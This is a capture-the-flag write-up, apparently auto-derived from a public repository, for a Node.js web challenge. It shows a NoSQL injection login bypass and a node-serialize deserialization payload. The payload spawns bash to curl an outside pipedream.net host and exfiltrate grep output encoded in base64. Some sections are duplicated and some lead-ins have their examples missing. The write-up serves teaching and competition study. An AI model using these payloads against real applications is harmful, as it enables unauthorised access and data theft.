# Web 04

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D0336E696B0208CB`
> Repository: perfectblue/ctf-writeups
> Original path: 2020/whitehat-grandprix-2020/web04/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/whitehat-grandprix-2020/web04/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** 2020
**Difficulty:** 

## Description

A nodejs application that first introduces a NoSQL injection in login page. We can bypass authentication by using username[$ne]=test&password[$ne]=test in the POST data when logging in.

## Concept

A nodejs application that first introduces a NoSQL injection in login page. We can bypass authentication by using username[$ne]=test&password[$ne]=test in the POST data when logging in.

## Objective

Reproduce the documented solution for Web 04 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- RCE

## Tools

curl

## Phases

### exploitation: RCE

We continue to enumerate users until we find user with admin permissions. This user was itachi. After logging in to this account we see new endpoint called /checktoken This endpoint accepts base64 encoded data to it. Example content: The data that is passed to the endpoint now looks like this: This is not a big deal, as the spawn function is allowed. The final payload that was used for flag exfiltration is shown below:

**Expected:** {"cookie":{"path":"/","_expires":null,"originalMaxAge":null,"httpOnly":true},"islogin":true,"isadmin":true,"username":"itachi","email":"itachi@whitehat.com","slogan":"Try Hard!!","country":"US"}
...
{"cookie":{"rce":"_$$ND_FUNC$$_function (){/* JS CODE HERE */}()"},"islogin":true,"isadmin":true,"username":"itachi","email":"itachi@whitehat.com","slogan":{"$ne":"Try Hard!!"},"country":{"toString":"XXXX"}}
...
{"cookie":{"rce":"_$$ND_FUNC$$_function (){\n \t throw require('child_process').spawn('bash', ['-c','curl https://enlo143u2fju.x.pipedream.net/$(grep -rain whitehat|base64 -w0)']);\n }()"},"islogin":true,"isadmin":true,"username":"itachi","email":"itachi@whitehat.com","slogan":{"$ne":"Try Hard!!"},"country":{"toString":"XXXX"}}

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2020/whitehat-grandprix-2020/web04/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/whitehat-grandprix-2020/web04/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
